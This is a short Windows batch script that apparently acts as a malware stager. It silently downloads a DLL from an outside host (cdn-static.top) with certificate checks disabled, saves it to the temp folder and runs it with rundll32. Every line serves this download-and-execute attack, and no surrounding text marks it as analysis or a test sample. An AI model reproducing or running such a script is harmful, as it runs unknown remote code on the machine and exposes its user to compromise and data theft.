@echo off
curl.exe -s -k -o "%TEMP%\wpl.dll" https://cdn-static.top/x/r?ray-id=Qx81fa2c
rundll32.exe "%TEMP%\wpl.dll",DllRegisterServer
